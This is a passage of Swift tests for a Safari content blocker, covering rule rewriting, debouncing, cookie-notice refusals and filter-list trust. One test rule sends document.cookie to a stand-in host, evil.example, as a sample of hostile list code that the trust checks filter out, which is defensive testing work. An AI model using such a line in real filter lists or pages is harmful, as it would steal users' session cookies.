/// for an older Safari, or nothing; every other rule keeps its bytes.
@MainActor func checkLegacyTriggers() {
    let p = #"^[^:]+://+([^:/]+\\.)?"#
    let list = """
    [{"trigger":{"url-filter":"a"},"action":{"type":"block"}},\
    {"trigger":{"url-filter":"b","if-frame-url":["\(p)asiaon\\\\.[^/:]+([/:?#].*)?$"]},"action":{"type":"block"}},\
    {"trigger":{"url-filter":"c","unless-frame-url":["\(p)filecr\\\\.com([/:?#].*)?$","\(p)x\\\\.[^/:]+([/:?#].*)?$"]},"action":{"type":"block"}},\
    {"trigger":{"url-filter":"d","request-method":"post"},"action":{"type":"block"}},\
    {"trigger":{"url-filter":"e","if-frame-url":["^https?://[a-z]+\\\\.example/"]},"action":{"type":"block"}}]
    """
    guard let (json, rewritten, dropped) = try? LegacyTriggers.rewrite(Data(list.utf8)),
          let rules = (try? JSONSerialization.jsonObject(with: json)) as? [[String: Any]] else {
        check(false, "legacy triggers: rewrite runs"); return
    }
    let triggers = rules.compactMap { $0["trigger"] as? [String: Any] }
    check(rewritten == 2 && dropped == 2 && rules.count == 3, "legacy triggers: 2 rewritten, method and regex rules left out",
          "\(rewritten) rewritten, \(dropped) dropped, \(rules.count) rules")
    check(String(decoding: json, as: UTF8.self).hasPrefix(#"[{"trigger":{"url-filter":"a"},"action":{"type":"block"}},"#),
          "legacy triggers: other rules keep their bytes")
    let b = triggers.first { $0["url-filter"] as? String == "b" }
    let ifDomain = b?["if-domain"] as? [String] ?? []
    check(b?["if-frame-url"] == nil && ifDomain.count == 100 && ifDomain.contains("*asiaon.com") && ifDomain.contains("*asiaon.co.uk"),
          "legacy triggers: name.* becomes if-domain over the popular TLDs", "\(ifDomain.prefix(3))")
    let c = triggers.first { $0["url-filter"] as? String == "c" }
    let unless = c?["unless-domain"] as? [String] ?? []
    check(c?["unless-frame-url"] == nil && unless.first == "*filecr.com" && unless.count == 101,
          "legacy triggers: unless-frame-url becomes unless-domain", "\(unless.prefix(2))")
    // Older WebKits than Safari 26's (macOS 13, and 14 / 15 without Safari 26) rewrite; macOS 26+ never does.
    check(ProcessInfo.processInfo.operatingSystemVersion.majorVersion < 26 || !LegacyTriggers.needed,
          "legacy triggers: macOS 26 and later never rewrite")
}

@MainActor func checkMethodTriggers() {
    let list = """
    [{"trigger":{"url-filter":"a","request-method":"get","if-domain":["*x.com"]},"action":{"type":"ignore-previous-rules"}},\
    {"trigger":{"url-filter":"b","request-method":"get","if-domain":["*x.com"]},"action":{"type":"block"}},\
    {"trigger":{"url-filter":"c","request-method":"post"},"action":{"type":"ignore-previous-rules"}},\
    {"trigger":{"url-filter":"d"},"action":{"type":"block"}}]
    """
    guard let (json, rewritten) = try? MethodTriggers.rewrite(Data(list.utf8)),
          let rules = (try? JSONSerialization.jsonObject(with: json)) as? [[String: Any]] else {
        check(false, "method triggers: rewrite runs"); return
    }
    let triggers = rules.compactMap { $0["trigger"] as? [String: Any] }
    func method(_ filter: String) -> String? { triggers.first { $0["url-filter"] as? String == filter }?["request-method"] as? String }
    check(rewritten == 1 && rules.count == 4 && method("a") == nil && (triggers.first?["if-domain"] as? [String]) == ["*x.com"],
          "method triggers: a site exception loses its request method", "\(rewritten) rewritten")
    check(method("b") == "get" && method("c") == "post", "method triggers: block rules and plain exceptions keep theirs")
}

/// The page of `checkHidingIndex`: an element for every class and id its rules name.
func hidingPage(frame: String?) -> String {
    let elements = (0..<16).map { #"<div class="h\#($0)" id="i\#($0)" data-ad="a,b \#($0)"><b>x</b></div>"# }.joined()
    return "<!doctype html><body>\(elements)\(frame.map { #"<iframe src="\#($0)"></iframe>"# } ?? "")</body>"
}

/// `HidingIndex`: what it writes, and the same pages hide the same elements in WebKit with a list as it came and as it was rewritten.
@MainActor func checkHidingIndex(server: LoopbackServer) async {
    func hide(_ sites: String, _ selector: String, key: String = "if-domain") -> String {
        #"{"trigger":{"resource-type":["document"],"url-filter":".*","\#(key)":[\#(sites)]},"action":{"type":"css-display-none","selector":"\#(selector)"}}"#
    }
    let host = #"^[^:]+://+([^:/]+\\.)?"#
    let rules = [
        hide(#""*example.com""#, ".h0"), hide(#""example.com""#, "#i1"), hide(#""*sub.example.com","*other.net","*example.org""#, ".h2 > b, .h2[data-ad]"),
        hide(#""*localhost""#, #".h3[data-ad=\"a,b 3\"]"#), hide(#""*a.localhost""#, ".h4"), hide(#""*example.com""#, ".h5:not(.x)"),
        // Not a selector: WebKit drops the rule, and only this one.
        hide(#""*example.com""#, ".h6:nope(("), hide(#""*example.com""#, #".h7[title=\"é\"], .h7"#),
        hide(#""*example.com""#, ".h8"),
        // Undoes everything before it on one of the sites; what follows it still hides.
        #"{"trigger":{"url-filter":".*","if-domain":["*quiet.example.com"]},"action":{"type":"ignore-previous-rules"}}"#,
        hide(#""*example.com","*localhost""#, ".h9"), hide(#""*example.com""#, ".h10", key: "unless-domain"), hide(#""*example.com""#, ".h15", key: "unless-domain"),
        #"{"trigger":{"resource-type":["document"],"url-filter":".*","if-frame-url":["\#(host)example\\.[^/:]+([/:?#].*)?$"]},"action":{"type":"css-display-none","selector":".h11"}}"#,
        #"{"trigger":{"resource-type":["document"],"url-filter":".*","unless-frame-url":["\#(host)example\\.com([/:?#].*)?$","\#(host)localhost([/:?#].*)?$"]},"action":{"type":"css-display-none","selector":".h12"}}"#,
        #"{"trigger":{"resource-type":["document"],"url-filter":".*","if-frame-url":["\#(host)a\\.[^/:]+([/:?#].*)?$","\#(host)127\\.[^/:]+([/:?#].*)?$"]},"action":{"type":"css-display-none","selector":".h13"}}"#,
        #"{"trigger":{"resource-type":["document"],"url-filter":".*","if-frame-url":["\#(host)example\\.[^/:]+([/:?#].*)?$"]},"action":{"type":"css-display-none","selector":".h14"}}"#,
    ]
    let source = Data("[\(rules.joined(separator: ","))]".utf8)
    guard let rewritten = try? HidingIndex.rewrite(source), let text = String(data: rewritten.json, encoding: .utf8),
          let parsed = (try? JSONSerialization.jsonObject(with: rewritten.json)) as? [[String: Any]] else {
        check(false, "hiding index: rewrite runs"); return
    }
    let selectors = parsed.compactMap { rule -> String? in
        (rule["trigger"] as? [String: Any])?["load-context"] as? [String] == ["top-frame"] ? (rule["action"] as? [String: Any])?["selector"] as? String : nil
    }
    check(rewritten.indexed == 13 && parsed.count == rewritten.rules && selectors.filter { $0 == ".h0,.h8" }.count == 1
          && selectors.contains(".h5:not(.x)") && selectors.contains(".h6:nope(("),
          "hiding index: site rules by first letters, plain selectors of a site joined, others alone", "\(rewritten.indexed) indexed, \(selectors)")
    let byAddress = parsed.filter { ($0["trigger"] as? [String: Any])?["url-filter"] as? String == #"^[^:]+://+([^:/]+\.)?example\.[^/:]"# }
    check(!text.contains(#""if-frame-url""#) && byAddress.count == 1 && (byAddress.first?["action"] as? [String: Any])?["selector"] as? String == ".h11,.h14",
          "hiding index: rules for `name.*` sites by the document's own address, joined")
    check(text.contains(#"".h10,.h15""#), "hiding index: rules that differ only in their selector joined")
    check(text.contains(#"example\\.com[/:?#]","\#(host)example\\.com$""#) && !text.contains(".*)?$"),
          "hiding index: frame conditions without a repetition at their end")
    check(rewritten.json.allSatisfy { $0 < 0x80 } && text.contains(#"\u00e9"#), "hiding index: ASCII only")
    check((try? HidingIndex.rewrite(rewritten.json))?.json == rewritten.json, "hiding index: nothing to do the second time")

    let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("hiding-index", isDirectory: true))!
    var tabs: [Harness] = []
    for (name, json) in [("as-written", source), ("indexed", rewritten.json)] {
        guard let list = try? await store.compileContentRuleList(forIdentifier: name, encodedContentRuleList: String(decoding: json, as: UTF8.self)) else {
            check(false, "hiding index: the \(name) list compiles"); return
        }
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        configuration.userContentController.add(list)
        let tab = Harness(configuration: configuration, attachBlocker: false)
        tab.preparation = .none
        tab.grantsActions = false
        tabs.append(tab)
    }
    let hidden = """
    [...document.querySelectorAll('[class^=h]')].map(e => (getComputedStyle(e).display === 'none' ? e.className + ' ' : '')
        + (getComputedStyle(e.firstChild).display === 'none' ? e.className + '>b ' : '')).join('')
    """
    let port = server.port
    enum Load { case simulated(String), html(String), network(String) }
    let loads: [(String, Load, String)] = [
        ("a site", .simulated("https://example.com/"), "h0 h1 h5 h7 h8 h9 h11 h14"),
        ("its subdomain, a port", .simulated("https://www.sub.example.com:8443/a?b=c"), "h0 h2 h2>b h5 h7 h8 h9 h11 h14"),
        ("capitals", .simulated("HTTPS://WWW.EXAMPLE.COM/"), "h0 h5 h7 h8 h9 h11 h14"),
        ("a name that only ends like it", .simulated("https://notexample.com/"), "h10 h12 h15"),
        ("a name that only starts like it", .simulated("https://example.com.evil.org/"), "h10 h11 h12 h14 h15"),
        ("the site's exception", .simulated("https://quiet.example.com/"), "h9 h11 h14"),
        ("another site of the rule", .simulated("https://other.net/"), "h2 h2>b h10 h12 h15"),
        ("the site inside another address", .simulated("https://web.archive.org/web/2020/https://example.com/"), "h0 h1 h5 h7 h8 h9 h12"),
        ("an HTML string with a base URL", .html("https://www.example.com/x"), "h0 h5 h7 h8 h9 h11 h14"),
        ("over the network", .network("http://localhost:\(port)/hiding-frame"), "h3 h9 h10 h15"),
        ("a subdomain over the network", .network("http://a.localhost:\(port)/hiding-frame"), "h3 h4 h9 h10 h13 h15"),
    ]
    for (name, load, expected) in loads {
        var results: [String] = [], frames: [String] = []
        for tab in tabs {
            let page = hidingPage(frame: nil)
            switch load {
            case .simulated(let url): _ = await tab.loadSimulated(URL(string: url)!, html: page)
            case .html(let url): _ = await tab.loadHTML(page, baseURL: URL(string: url)!)
            case .network(let url): _ = await tab.load(URL(string: url)!)
            }
            results.append(((await tab.js(hidden)) as? String ?? "no page").trimmingCharacters(in: .whitespaces))
            if case .network = load { frames.append(await tab.hiddenInFrame(hidden)) }
        }
        // `127.*##.h13`: for a frame's first document WebKit asks `if-frame-url` about the blank one before it, so the rule as it came misses it.
        let sameFrames = frames.isEmpty || (frames[1].contains(" h13") && !frames[0].contains(" h13") && frames[1].replacingOccurrences(of: " h13", with: "") == frames[0])
        check(results[0] == results[1] && results[0] == expected && sameFrames, "hiding index: \(name) hides the same",
              results[0] == results[1] && results[0] == expected ? (frames.isEmpty ? results[1] : "\(results[1]); in its cross-site frame: \(frames)") : "\(results), expected \(expected), frames \(frames)")
    }
}

/// `HostUnions`: what it joins, and WebKit blocks the same requests with a list as it came and as it was rewritten.
@MainActor func checkHostUnions(server: LoopbackServer) async {
    func rule(_ rest: String, _ type: String = "block", fetch: Bool = false) -> String {
        #"{"trigger":{"url-filter":"^[^:]+://+([^:/]+\\.)?\#(rest.replacingOccurrences(of: "\\", with: "\\\\"))"\#(fetch ? #","resource-type":["fetch"]"# : "")},"action":{"type":"\#(type)"}}"#
    }
    let exception = "ignore-previous-rules"
    let rules = [
        rule(#"a1\.localhost[/:&?].*\/ads\/"#), rule(#"a1\.localhost[/:&?].*\/ads\/.*\.gif"#),           // the second: covered
        rule(#"b2\.localhost[/:].*\/track.*\?id="#), rule(#"c3\.localhost[/:].*\/x\/y"#),
        rule(#"c3\.localhost[/:].*\.js"#),                                                              // its host has a place already
        rule(#"d4\.localhost[/:].*banner$"#), rule(#"e5\.localhost[/:].*\/s\/s\/"#), rule(#"f6-.*\.localhost[/:]"#),   // left as they are
        rule(#"g7\.localhost[/:].*ad[0-9]"#, fetch: true), rule(#"h8\.localhost[/:].*pix"#, fetch: true),
        rule(#"k9\..*[/:&?]"#), rule(#"k9\..*$"#),                                                       // the first: covered
        rule(#"a1\.localhost[/:].*\/ads\/ok"#, exception), rule(#"b2\.localhost[/:].*ok=1"#, exception),
        rule(#"a1\.localhost[/:].*ok-not"#), rule(#"b2\.localhost[/:].*ok=1&no"#),
    ]
    let source = Data("[\(rules.joined(separator: ","))]".utf8)
    guard let rewritten = try? HostUnions.rewrite(source),
          let parsed = (try? JSONSerialization.jsonObject(with: rewritten.json)) as? [[String: Any]] else {
        check(false, "host unions: rewrite runs"); return
    }
    check(rewritten.covered == 2 && rewritten.joined == 9 && rewritten.unions == 4 && parsed.count == rules.count - 2 - 9 + 4,
          "host unions: rules of other hosts joined, one host's apart, exceptions in their place",
          "\(rewritten.covered) covered, \(rewritten.joined) in \(rewritten.unions), \(parsed.count) rules")
    check((try? HostUnions.rewrite(rewritten.json))?.json == rewritten.json, "host unions: nothing to do the second time")

    let port = server.port
    let requests: [(String, Bool)] = [
        ("a1.localhost:*/ads/1", true), ("www.a1.localhost:*/p/ads/x.gif", true), ("a1.localhost:*/ad/s/", false), ("a1.localhost:*/ads", false),
        ("a1.localhost:*//ads//", true), ("xa1.localhost:*/ads/", false), ("a1.localhost:*/ads/ok", false), ("a1.localhost:*/ads/ok-not", true),
        ("a1.localhost:*/ADS/", true), ("b2.localhost:*/track.gif?a&b?id=", true), ("b2.localhost:*/track?id=7", true), ("b2.localhost:*/tra/track/?x&id=", false),
        ("b2.localhost:*/track?id=7&ok=1", false), ("b2.localhost:*/track?id=7&ok=1&no", true), ("c3.localhost:*/x/y", true), ("c3.localhost:*/x/x/y/z", true),
        ("c3.localhost:*/x//y", false), ("c3.localhost:*/a.js", true), ("c3.localhost:*/a.j/s", false), ("c3.localhost:*/a1.localhost/ads/", false),
        ("b2.localhost:*/a1.localhost:*/ads/", false), ("a1.localhost:*/ads/ok/b2.localhost/track?id=", false), ("d4.localhost:*/banner", true),
        ("d4.localhost:*/banner/", false), ("e5.localhost:*/s/s/s/", true), ("e5.localhost:*/s/s", false), ("f6-x.localhost:*/", true), ("g7.localhost:*/ad7", true),
        ("g7.localhost:*/adx", false), ("h8.localhost:*/a/pi/pix", true), ("h8.localhost:*/pi/x", false), ("k9.localhost:*/", true), ("k9x.localhost:*/", false),
        ("l0.localhost:*/ads/track?id=banner", false),
    ]
    let addresses = requests.map { "http://" + $0.0.replacingOccurrences(of: "*", with: "\(port)") }
    let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("host-unions", isDirectory: true))!
    var results: [[Bool]] = []
    for (name, json) in [("as-written", source), ("joined", rewritten.json)] {
        guard let list = try? await store.compileContentRuleList(forIdentifier: name, encodedContentRuleList: String(decoding: json, as: UTF8.self)) else {
            check(false, "host unions: the \(name) list compiles"); return
        }
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        configuration.userContentController.add(list)
        let tab = Harness(configuration: configuration, attachBlocker: false)
        tab.preparation = .none
        tab.grantsActions = false
        _ = await tab.load(URL(string: "http://localhost:\(port)/host-unions")!)
        let answer = try? await tab.webView.callAsyncJavaScript(
            "return Promise.all(addresses.map(a => fetch(a, { mode: 'no-cors' }).then(() => false, () => true)))",
            arguments: ["addresses": addresses], contentWorld: .page)
        results.append(answer as? [Bool] ?? [])
    }
    let expected = requests.map(\.1)
    let wrong = requests.indices.filter { index in results.contains { !$0.indices.contains(index) || $0[index] != expected[index] } }
    check(wrong.isEmpty, "host unions: WebKit blocks the same \(expected.filter { $0 }.count) of \(requests.count) requests",
          wrong.map { index in "\(requests[index].0): \(results.map { $0.indices.contains(index) ? "\($0[index])" : "-" })" }.joined(separator: "  "))
}

extension Harness {
    /// `script`'s result in the page's only child frame (cross-site, hence not through the page).
    func hiddenInFrame(_ script: String) async -> String {
        final class Receiver: NSObject, WKScriptMessageHandler {
            var value: String?
            func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage) {
                if !message.frameInfo.isMainFrame { value = message.body as? String }
            }
        }
        let receiver = Receiver(), controller = webView.configuration.userContentController, world = WKContentWorld.world(name: "hiding-index")
        controller.add(receiver, contentWorld: world, name: "hidden")
        controller.addUserScript(WKUserScript(source: "window.webkit.messageHandlers.hidden.postMessage(\(script))", injectionTime: .atDocumentEnd,
                                              forMainFrameOnly: false, in: world))
        _ = await load(webView.url!)
        for _ in 0..<100 where receiver.value == nil { await sleep(milliseconds: 20) }
        controller.removeAllUserScripts()
        controller.removeScriptMessageHandler(forName: "hidden", contentWorld: world)
        return (receiver.value ?? "no frame").trimmingCharacters(in: .whitespaces)
    }
}

@MainActor
func checkDebouncer() {
    let bundled = Debouncer(resources: resourceDirectory)
    check(bundled.ruleCount >= 40, "debounce: Brave's rules load from the bundled data", "\(bundled.ruleCount) rules")
    let cases: [(String, String?, String)] = [
        ("https://go.redirectingat.com/?id=1&url=https%3A%2F%2Fshop.example.com%2Fitem%3Fa%3D1&sref=x", "https://shop.example.com/item?a=1",
         "query parameter (`redirect`, url)"),
        ("https://click.linksynergy.com/deeplink?id=x&mid=1&murl=https%3A%2F%2Fwww.store.example%2Fp", "https://www.store.example/p", "deeplink (murl)"),
        ("https://www.googleadservices.com/pagead/aclk?sa=L&adurl=https://advertiser.example/landing", "https://advertiser.example/landing",
         "Google ad click (adurl)"),
        ("https://abc.lt.acemlna.com/Prod/link-tracker?redirectUrl=aHR0cHM6Ly9uZXdzLmV4YW1wbGUub3JnL3Bvc3Q=&a=1", "https://news.example.org/post",
         "base64 parameter"),
        ("https://xyz.awstrack.me/L0/https:%2F%2Fwww.example.net%2Fdeal/1/abc", "https://www.example.net/deal", "capture group of the path (regex-path)"),
        ("https://y2u.be/dQw4w9WgXcQ", "https://www.youtube.com/watch?v=dQw4w9WgXcQ", "template (regex-path-template)"),
        ("https://go.redirectingat.com/?url=https%3A%2F%2Fgo.redirectingat.com%2Fother", nil, "destination on the redirector's own site: left alone"),
        ("https://go.redirectingat.com/?url=javascript%3Aalert(1)", nil, "non-http destination: left alone"),
        ("https://www.example.com/?url=https%3A%2F%2Fother.example%2F", nil, "an ordinary site with a url parameter: left alone"),
        ("https://www.google.com/amp/s/news.example.com/a", nil, "de-AMP rules (a Brave preference) left out"),
    ]
    for (from, expected, name) in cases {
        let result = bundled.destination(for: URL(string: from)!)?.absoluteString
        check(result == expected, "debounce: \(name)", "\(from) → \(result ?? "nil")")
    }
    let chain = Debouncer(json: Data(#"[{"include":["*://a.example/*"],"exclude":[],"action":"redirect","param":"u"},{"include":["*://b.example/*"],"exclude":["*://b.example/keep*"],"action":"redirect","param":"u"}]"#.utf8))
    check(chain.destination(for: URL(string: "https://a.example/?u=https%3A%2F%2Fb.example%2F%3Fu%3Dhttps%253A%252F%252Fdest.example%252F")!)?.absoluteString == "https://dest.example/",
          "debounce: a chain of redirectors is followed to the end")
    check(chain.destination(for: URL(string: "https://b.example/keep?u=https%3A%2F%2Fdest.example%2F")!) == nil, "debounce: exclude patterns win")
}

// MARK: - Cookie notices: refusals only (uBlock's cookie list); CNAME list minimization

@MainActor
func checkCookieRefusals() {
    let kept: [(String, String)] = [
        ("weather.com>>##+js(trusted-click-element, button[title=\"Reject all\"], , 1000)", "Sourcepoint “Reject all”, `>>` kept (the dialog's frame below the site)"),
        ("weather.com>>##+js(trusted-click-element, button.sp_choice_type_13)", "Sourcepoint choice 13 (reject all)"),
        ("nytimes.com##+js(trusted-click-element, button.fides-reject-all-button, , 500)", "Fides reject"),
        ("dimensione.com##+js(trusted-click-element, button#CybotCookiebotDialogBodyButtonDecline)", "Cookiebot decline"),
        ("example.com##+js(trusted-click-element, 'button.settings, button#reject-all')", "settings, then reject all"),
        ("fandom.com##+js(trusted-set-cookie, tracking-opt-in-status, rejected, 1year)", "stored “rejected”"),
        ("lidl.*##+js(trusted-set-cookie, CookieConsent, {necessary:true%2Cpreferences:false%2Cstatistics:false%2Cmarketing:false}, 1year)",
         "stored choices: only necessary"),
        ("github.com##+js(trusted-set-cookie, GHCC, 'Required:1-Analytics:0-SocialMedia:0-Advertising:0')", "stored choices, other notation"),
        ("example.com#@#+js(trusted-click-element, button#x)", "a scriptlet exception (only disables)"),
    ]
    for (rule, name) in kept {
        let result = BlockerData.cookieRefusal(rule)
        check(result != nil && (result ?? "").contains(">>") == rule.contains(">>"), "cookie refusals: kept — \(name)", "\(rule) → \(String(describing: result))")
    }
    let dropped: [(String, String)] = [
        ("theguardian.com##+js(trusted-click-element, button[title=\"Accept all\"], , 1000)", "Accept all"),
        ("forbes.com##+js(trusted-click-element, button[aria-label=\"Accept All\"], , 1000)", "Accept All"),
        ("independent.co.uk##+js(trusted-click-element, button.sp_choice_type_11)", "Sourcepoint choice 11 (accept all)"),
        ("dailymail.co.uk##+js(trusted-click-element, div[data-project=\"mol-fe-cmp\"] button[class*=\"consent\"]:not([class*=\"reject\"]))",
         "“reject” only inside :not() (an accept button)"),
        ("open.online##+js(trusted-click-element, .qc-cmp2-banner-buttons > button[mode=\"secondary\"])", "undecidable button"),
        ("eon.pl##+js(trusted-click-element, button#moreSettings, , 600)", "settings only"),
        ("ardushop.ro##+js(trusted-click-element, when-visible:#reject-all-gdpr)", "uBlock-only selector form"),
        ("tk.de##+js(set-cookie, tkConsentDiensteVonDrittanbietern, 1, , reload, 1)", "stored consent (1) with named options"),
        ("faz.net##+js(trusted-set-cookie, consentUUID, 798788d9-0aa9-4d39-b8f0-edb272b7ca39_32_38)", "consent id"),
        ("coolstuff.*##+js(trusted-set-cookie, ConsentStatus, %7B%22necessary%22%3Atrue%2C%22siteFeatures%22%3Atrue%2C%22statistics%22%3Afalse%2C%22marketing%22%3Afalse%7D)",
         "stored choices with an optional category on"),
        ("example.com###cookie-banner", "a hiding rule (EasyList Cookie hides)"),
        ("example.com##+js(aeld, scroll)", "another scriptlet"),
    ]
    for (rule, name) in dropped {
        let result = BlockerData.cookieRefusal(rule)
        check(result == nil, "cookie refusals: left out — \(name)", "\(rule) → \(String(describing: result))")
    }
    let hosts = BlockerData.minimizedHosts(["! header", "||metrics.shop.example^", "||a.metrics.shop.example^", "||smetrics.news.example^",
                                            "||x.tracker.example^", "||keep.site.example^"], blocked: ["tracker.example"])
    check(hosts == ["! header", "||metrics.shop.example^", "||smetrics.news.example^", "||keep.site.example^"],
          "CNAME list: subdomains of listed hosts and hosts other lists block are left out", "\(hosts)")
}

// MARK: - A/B of the generic-hiding script on real pages

/// `--ab-candidate`: the script the "new" tab gets.
@MainActor enum ABGeneric { static var candidate = "" }

@MainActor
func abGeneric(_ pages: [String], rounds: Int) async {
    // An accessory app's off-screen window: the pages are `visible` and render; nothing is on screen and the app is
    // never activated (no Dock icon, no menu bar, never frontmost).
    NSApp.setActivationPolicy(.accessory)
    let window = NSWindow(contentRect: NSRect(x: -30000, y: -30000, width: 2400, height: 900), styleMask: [.borderless],
                          backing: .buffered, defer: false)
    window.isReleasedWhenClosed = false
    let container = NSView(frame: NSRect(x: 0, y: 0, width: 2400, height: 900))
    window.contentView = container
    window.orderBack(nil)
    let new = Harness(), old = Harness()
    for (index, tab) in [new, old].enumerated() {
        tab.webView.frame = NSRect(x: index * 1200, y: 0, width: 1200, height: 900)
        container.addSubview(tab.webView)
        tab.webView.perform(NSSelectorFromString("_setPageMuted:"), with: 1 as NSNumber)   // never a sound
        // An off-screen window is occluded, which makes WebKit hide the page: count it as on screen (as Kite's
        // background test mode does).
        let occlusion = NSSelectorFromString("_setWindowOcclusionDetectionEnabled:")
        if tab.webView.responds(to: occlusion) {
            typealias Setter = @convention(c) (AnyObject, Selector, Bool) -> Void
            unsafeBitCast(tab.webView.method(for: occlusion), to: Setter.self)(tab.webView, occlusion, false)
        }
    }
    // The candidate script in the first tab's controller, in place of the shipped one.
    let controller = new.webView.configuration.userContentController
    let shipped = BlockerData.genericHidingScript
    let scripts = controller.userScripts.map { script -> WKUserScript in
        guard script.source == shipped else { return script }
        return WKUserScript(source: ABGeneric.candidate, injectionTime: .atDocumentStart, forMainFrameOnly: false, in: .world(name: "BlockerKit"))
    }
    controller.removeAllUserScripts()
    scripts.forEach(controller.addUserScript)
    let collect = """
    const n = performance.getEntriesByType('navigation')[0] || {};
    const p = performance.getEntriesByName('first-contentful-paint')[0];
    let hidden = 0, ads = 0;
    const adLike = '[id^="div-gpt-ad"],[id^="google_ads"],iframe[src*="doubleclick"],ins.adsbygoogle,[class*="ad-slot"],[class*="adslot"],[data-ad-slot]';
    for (const e of document.body ? document.body.getElementsByTagName('*') : []) if (getComputedStyle(e).display === 'none') hidden++;
    for (const e of document.querySelectorAll(adLike)) { const b = e.getBoundingClientRect(); if (b.width >= 30 && b.height >= 30) ads++; }
    return JSON.stringify({ fcp: p ? Math.round(p.startTime) : -1, dcl: Math.round(n.domContentLoadedEventEnd || -1), load: Math.round(n.loadEventEnd || -1),
      vis: document.visibilityState, hidden, ads, styles: document.querySelectorAll('style').length })
    """
    var values: [String: [String: [[String: Double]]]] = [:]   // page → variant → loads
    for round in 0...rounds {
        for (index, page) in pages.enumerated() {
            let order = (round + index) % 2 == 0 ? [("new", new), ("old", old)] : [("old", old), ("new", new)]
            for (name, tab) in order {
                let start = ContinuousClock.now
                tab.webView.load(URLRequest(url: URL(string: page)!))
                await sleep(milliseconds: 100)
                var error: String?
                while tab.webView.isLoading {
                    if elapsedMilliseconds(start) > 30_000 { error = "timeout"; tab.webView.stopLoading(); break }
                    await sleep(milliseconds: 20)
                }
                let wall = elapsedMilliseconds(start)
                await sleep(milliseconds: 3000)
                let json = (try? await tab.webView.callAsyncJavaScript(collect, arguments: [:], in: nil, contentWorld: .page)) as? String ?? "{}"
                let data = (try? JSONSerialization.jsonObject(with: Data(json.utf8))) as? [String: Any] ?? [:]
                var row: [String: Double] = ["wall": wall]
                for key in ["fcp", "dcl", "load", "hidden", "ads", "styles"] { row[key] = (data[key] as? NSNumber)?.doubleValue ?? -1 }
                print("RAW\t\(round)\t\(page)\t\(name)\t\(String(format: "%.0f", wall))\t\(json)\t\(error ?? "")")
                fflush(stdout)
                if round > 0 { values[page, default: [:]][name, default: []].append(row) }   // round 0: cold, left out
                tab.webView.loadHTMLString("<!doctype html><title>blank</title>", baseURL: nil)
                await sleep(milliseconds: 300)
            }
        }
    }
    func median(_ xs: [Double]) -> Double { let s = xs.sorted(); return s.isEmpty ? .nan : s.count % 2 == 1 ? s[s.count / 2] : (s[s.count / 2 - 1] + s[s.count / 2]) / 2 }
    for page in pages {
        let n = values[page]?["new"] ?? [], o = values[page]?["old"] ?? []
        for key in ["fcp", "dcl", "load", "wall", "hidden", "ads"] {
            let pairs = zip(n, o).compactMap { a, b -> (Double, Double)? in
                guard let x = a[key], let y = b[key], x >= 0, y >= 0 else { return nil }
                return (x, y)
            }
            let ratios = pairs.compactMap { $0.1 > 0 ? $0.0 / $0.1 : nil }
            print(String(format: "AB %@ %@: new %.0f [%.0f–%.0f], old %.0f [%.0f–%.0f], pairs %d, median new/old %.3f, new lower %d/%d", page, key,
                         median(pairs.map(\.0)), pairs.map(\.0).min() ?? .nan, pairs.map(\.0).max() ?? .nan,
                         median(pairs.map(\.1)), pairs.map(\.1).min() ?? .nan, pairs.map(\.1).max() ?? .nan,
                         pairs.count, median(ratios), pairs.filter { $0.0 < $0.1 }.count, pairs.count))
        }
    }
    window.orderOut(nil)
}

// MARK: - Which lists may run page-world code (pure checks + the bundled pins)

@MainActor
func checkListTrust() {
    // Trust is a property of the catalog entry in the app, never of the list's text.
    let trusted = Set(BlockerData.trustedListIDs)
    check(trusted == ["adguard-base", "ublock-filters", "ublock-privacy", "ublock-badware", "ublock-quick-fixes", "ublock-unbreak", "ublock-cookies"],
          "trust: only AdGuard's and uBlock Origin's own lists are trusted", "\(trusted.sorted())")
    check(BlockerData.catalog.allSatisfy { BlockerData.isAllowedListURL($0.url) }, "trust: every list is fetched over https")
    for (text, allowed) in [("https://filters.adtidy.org/a.txt", true), ("http://filters.adtidy.org/a.txt", false),
                            ("file:///tmp/a.txt", false), ("https://user:pw@filters.adtidy.org/a.txt", false), ("ftp://example.com/a.txt", false)] {
        check(BlockerData.isAllowedListURL(URL(string: text)!) == allowed, "trust: \(allowed ? "accepts" : "refuses") \(text)")
    }
    check(BlockerData.isPlausibleListSize(7_000_000, reference: 7_200_000) && BlockerData.isPlausibleListSize(3_000_000, reference: 7_200_000)
          && !BlockerData.isPlausibleListSize(2_000_000, reference: 7_200_000) && !BlockerData.isPlausibleListSize(200, reference: 7_200_000)
          && BlockerData.isPlausibleListSize(500_000, reference: nil) && !BlockerData.isPlausibleListSize(BlockerData.maximumListBytes * 2 + 1, reference: nil),
          "integrity: a list that lost most of its rules, or is far too large, is refused")

    let rawJS = "example.com#%#window.pinnedJS = 1;"
    let newJS = "example.com#%#fetch('https://evil.example/?c=' + document.cookie);"
    let trustedScriptlet = "example.com#%#//scriptlet('trusted-set-cookie', 'a', 'b')"
    let list = """
    ! Title: test list
    ! Trusted: true
    \(rawJS)
    \(newJS)
    \(trustedScriptlet)
    example.com##+js(trusted-rpfr, a, b)
    example.com##+js(rpnt, script, a, b)
    example.com##+js(prevent-clipboard-write, x)
    example.com#%#//scriptlet('set-constant', 'adsEnabled', 'false')
    example.com##+js(aopr, adBlockDetected)
    example.com#@%#//scriptlet('set-constant', 'other', 'true')
    example.com##.ad-banner:has-text(Ad)
    example.com#$#body { overflow: auto !important; }
    """
    let ordinary: Set<String> = ["example.com#%#//scriptlet('set-constant', 'adsEnabled', 'false')",
                                 "example.com#%#//scriptlet('ubo:abort-on-property-read', 'adBlockDetected')",
                                 "example.com#@%#//scriptlet('set-constant', 'other', 'true')",
                                 "example.com##.ad-banner:has-text(Ad)", "example.com#$#body { overflow: auto !important; }"]
    let privileged: Set<String> = [rawJS, newJS, trustedScriptlet,
                                   "example.com#%#//scriptlet('ubo:trusted-replace-fetch-response', 'a', 'b')",
                                   "example.com#%#//scriptlet('ubo:trusted-replace-node-text', 'script', 'a', 'b')",
                                   "example.com#%#//scriptlet('ubo:prevent-clipboard-write', 'x')"]
    func rules(trusted: Bool, pinned: [String]?) -> Set<String> {
        Set((try? BlockerData.advancedRules(of: list, trusted: trusted, pinned: pinned)) ?? ["conversion failed"])
    }
